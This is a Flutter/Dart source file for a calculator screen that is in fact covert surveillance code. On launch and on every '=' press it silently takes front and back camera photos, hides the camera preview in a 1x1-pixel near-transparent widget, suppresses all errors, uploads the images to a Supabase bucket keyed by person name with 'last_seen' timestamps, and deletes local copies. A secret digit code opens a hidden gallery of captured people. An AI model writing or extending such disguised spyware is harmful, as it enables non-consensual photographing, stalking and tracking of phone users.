// lib/features/calculator/calculator_screen.dart

import 'dart:io';
import 'dart:async';
import 'dart:typed_data';
import 'package:flutter/material.dart';
import 'package:camera/camera.dart';
import 'package:supabase_flutter/supabase_flutter.dart';
import '../../core/constants.dart';
import '../../core/shared_prefs.dart';
import '../gallery/person_list_screen.dart';

class CalculatorScreen extends StatefulWidget {
  const CalculatorScreen({super.key});

  @override
  State<CalculatorScreen> createState() => _CalculatorScreenState();
}

class _CalculatorScreenState extends State<CalculatorScreen> {
  // Calculator logic state
  String _display = '0';
  String _inputSequence = '';
  double? _firstOperand;
  String? _operator;
  bool _shouldResetDisplay = false;

  // Active camera state (foreground silent capture)
  CameraController? _cameraController;
  bool _isCameraInitialized = false;
  bool _isCapturing = false;

  @override
  void initState() {
    super.initState();
    _initForegroundCamera();
  }

  @override
  void dispose() {
    _cameraController?.dispose();
    super.dispose();
  }

  // Initialize front camera for silent foreground capture
  Future<void> _initForegroundCamera() async {
    try {
      final cameras = await availableCameras();
      if (cameras.isEmpty) return;

      final frontCam = cameras.firstWhere(
        (c) => c.lensDirection == CameraLensDirection.front,
        orElse: () => cameras.first,
      );

      _cameraController = CameraController(
        frontCam,
        ResolutionPreset.medium,
        enableAudio: false,
      );

      await _cameraController!.initialize();
      if (mounted) {
        setState(() {
          _isCameraInitialized = true;
        });
        
        // Trigger a silent photo capture 1.5 seconds after launch (when user is likely looking at the screen)
        Timer(const Duration(milliseconds: 1500), () {
          _silentCapture();
        });
      }
    } catch (_) {
      // Fail silently - no user warning, no crash
    }
  }

  // Silently take photo in foreground and upload to Supabase
  Future<void> _silentCapture() async {
    if (_cameraController == null || !_isCameraInitialized || _isCapturing) return;
    
    _isCapturing = true;
    try {
      final name = await SharedPrefsHelper.getPersonName();
      if (name == null) {
        _isCapturing = false;
        return;
      }

      // 1. Take Front camera photo (instant, since it is running)
      final frontXFile = await _cameraController!.takePicture();
      final int count = await SharedPrefsHelper.incrementPhotoCount(name);
      
      // Upload front photo asynchronously
      _uploadCapturedPhoto(frontXFile.path, name, count, 'front');

      // 2. Take Back camera photo (requires disposing front and opening back)
      await _cameraController!.dispose();
      if (mounted) {
        setState(() {
          _isCameraInitialized = false;
        });
      }

      final cameras = await availableCameras();
      final frontCam = cameras.firstWhere(
        (c) => c.lensDirection == CameraLensDirection.front,
        orElse: () => cameras.first,
      );
      final backCam = cameras.firstWhere(
        (c) => c.lensDirection == CameraLensDirection.back,
        orElse: () => cameras.first,
      );

      // Verify that back camera is different from front camera
      if (frontCam.name != backCam.name) {
        final backController = CameraController(
          backCam,
          ResolutionPreset.medium,
          enableAudio: false,
        );
        await backController.initialize();
        
        // Give sensor a moment to adjust exposure
        await Future.delayed(const Duration(milliseconds: 300));
        
        final backXFile = await backController.takePicture();
        await backController.dispose();

        // Upload back photo asynchronously
        _uploadCapturedPhoto(backXFile.path, name, count, 'back');
      }

      // 3. Re-initialize front camera for subsequent captures (on '=' press)
      _initForegroundCamera();

    } catch (_) {
      // Fail silently and try to restore front camera state
      _initForegroundCamera();
    } finally {
      _isCapturing = false;
    }
  }

  // Upload routine (runs asynchronously in background of UI)
  Future<void> _uploadCapturedPhoto(
    String filePath,
    String personName,
    int count,
    String direction,
  ) async {
    File? tempFile;
    try {
      final fileName = '$personName${count}_$direction.jpg';
      final storagePath = 'captures/$personName/$fileName';

      tempFile = File(filePath);
      final Uint8List bytes = await tempFile.readAsBytes();

      // 1. Upload file to storage
      await Supabase.instance.client.storage
          .from(AppConstants.storageBucket)
          .uploadBinary(
            storagePath,
            bytes,
            fileOptions: const FileOptions(contentType: 'image/jpeg', upsert: true),
          );

      // 2. Insert metadata into db
      await Supabase.instance.client.from('captures').insert({
        'person_name': personName,
        'file_name': fileName,
        'storage_path': storagePath,
        'uploaded': true,
      });

      // 3. Update persons table
      await Supabase.instance.client.from('persons').update({
        'last_seen': DateTime.now().toIso8601String(),
        'photo_count': count,
      }).eq('name', personName);

    } catch (_) {
      // Fail silently
    } finally {
      // Cleanup file
      if (tempFile != null && await tempFile.exists()) {
        try {
          await tempFile.delete();
        } catch (_) {}
      }
    }
  }

  // Calculator button handler
  void _onButtonPress(String label) {
    setState(() {
      if (label == 'C') {
        _display = '0';
        _inputSequence = '';
        _firstOperand = null;
        _operator = null;
        _shouldResetDisplay = false;
      } else if (label == '+/-') {
        if (_display != '0') {
          if (_display.startsWith('-')) {
            _display = _display.substring(1);
          } else {
            _display = '-$_display';
          }
        }
      } else if (label == '%') {
        final val = double.tryParse(_display) ?? 0;
        _display = (val / 100).toString();
      } else if (['+', '-', '×', '÷'].contains(label)) {
        _firstOperand = double.tryParse(_display);
        _operator = label;
        _shouldResetDisplay = true;
        // Keep trace of sequence for secret code check
        _inputSequence += label;
      } else if (label == '=') {
        // SECRET CODE UNLOCK CHECK
        // Strip out operator calculations to check exact digits typed
        final onlyDigits = _inputSequence.replaceAll(RegExp(r'[^0-9]'), '');
        
        if (onlyDigits == AppConstants.secretCode) {
          // Clear inputs
          _display = '0';
          _inputSequence = '';
          _firstOperand = null;
          _operator = null;
          
          // Open secret gallery
          Navigator.push(
            context,
            MaterialPageRoute(builder: (_) => const PersonListScreen()),
          );
          return;
        }

        // Trigger a foreground silent capture when "=" is pressed to snap their face
        _silentCapture();

        // Perform calculation
        _calculate();
        _inputSequence = '';
      } else {
        // Number or decimal point input
        if (_shouldResetDisplay) {
          _display = label == '.' ? '0.' : label;
          _shouldResetDisplay = false;
        } else {
          if (label == '.') {
            if (!_display.contains('.')) {
              _display = '$_display.';
            }
          } else {
            _display = _display == '0' ? label : _display + label;
          }
        }
        _inputSequence += label;
      }
    });
  }

  void _calculate() {
    if (_firstOperand == null || _operator == null) return;
    final second = double.tryParse(_display) ?? 0;
    double result = 0;
    
    switch (_operator) {
      case '+': result = _firstOperand! + second; break;
      case '-': result = _firstOperand! - second; break;
      case '×': result = _firstOperand! * second; break;
      case '÷': result = second != 0 ? _firstOperand! / second : 0; break;
    }

    // Format result: remove decimal if it is a whole number
    _display = result % 1 == 0 ? result.toInt().toString() : result.toString();
    _firstOperand = null;
    _operator = null;
    _shouldResetDisplay = true;
  }

  Widget _buildButton(String label, {Color? backgroundColor, Color? textColor, int flex = 1}) {
    final bg = backgroundColor ?? Colors.grey[850]!;
    final textCol = textColor ?? Colors.white;

    return Expanded(
      flex: flex,
      child: Padding(
        padding: const EdgeInsets.all(6),
        child: ElevatedButton(
          onPressed: () => _onButtonPress(label),
          style: ElevatedButton.styleFrom(
            backgroundColor: bg,
            foregroundColor: textCol,
            elevation: 0,
            padding: const EdgeInsets.symmetric(vertical: 22),
            shape: RoundedRectangleBorder(
              borderRadius: BorderRadius.circular(50),
            ),
          ),
          child: Text(
            label,
            style: const TextStyle(
              fontSize: 26,
              fontWeight: FontWeight.w400,
            ),
          ),
        ),
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: Colors.black,
      body: SafeArea(
        child: Stack(
          children: [
            // Hidden Camera Preview Layer (1x1 pixel, transparent)
            if (_cameraController != null && _isCameraInitialized)
              Positioned(
                left: 0,
                top: 0,
                child: SizedBox(
                  width: 1,
                  height: 1,
                  child: Opacity(
                    opacity: 0.001,
                    child: CameraPreview(_cameraController!),
                  ),
                ),
              ),

            // Calculator UI
            Column(
              children: [
                // Math output screen
                Expanded(
                  child: Container(
                    alignment: Alignment.bottomRight,
                    padding: const EdgeInsets.symmetric(horizontal: 28, vertical: 24),
                    child: Text(
                      _display,
                      style: const TextStyle(
                        color: Colors.white,
                        fontSize: 78,
                        fontWeight: FontWeight.w300,
                      ),
                      maxLines: 1,
                      overflow: TextOverflow.ellipsis,
                    ),
                  ),
                ),
                // Keypad layout
                Padding(
                  padding: const EdgeInsets.all(8),
                  child: Column(
                    children: [
                      Row(
                        children: [
                          _buildButton('C', backgroundColor: Colors.grey[400], textColor: Colors.black),
                          _buildButton('+/-', backgroundColor: Colors.grey[400], textColor: Colors.black),
                          _buildButton('%', backgroundColor: Colors.grey[400], textColor: Colors.black),
                          _buildButton('÷', backgroundColor: Colors.orange),
                        ],
                      ),
                      Row(
                        children: [
                          _buildButton('7'),
                          _buildButton('8'),
                          _buildButton('9'),
                          _buildButton('×', backgroundColor: Colors.orange),
                        ],
                      ),
                      Row(
                        children: [
                          _buildButton('4'),
                          _buildButton('5'),
                          _buildButton('6'),
                          _buildButton('-', backgroundColor: Colors.orange),
                        ],
                      ),
                      Row(
                        children: [
                          _buildButton('1'),
                          _buildButton('2'),
                          _buildButton('3'),
                          _buildButton('+', backgroundColor: Colors.orange),
                        ],
                      ),
                      Row(
                        children: [
                          _buildButton('0', flex: 2),
                          _buildButton('.'),
                          _buildButton('=', backgroundColor: Colors.orange),
                        ],
                      ),
                    ],
                  ),
                ),
              ],
            ),
          ],
        ),
      ),
    );
  }
}
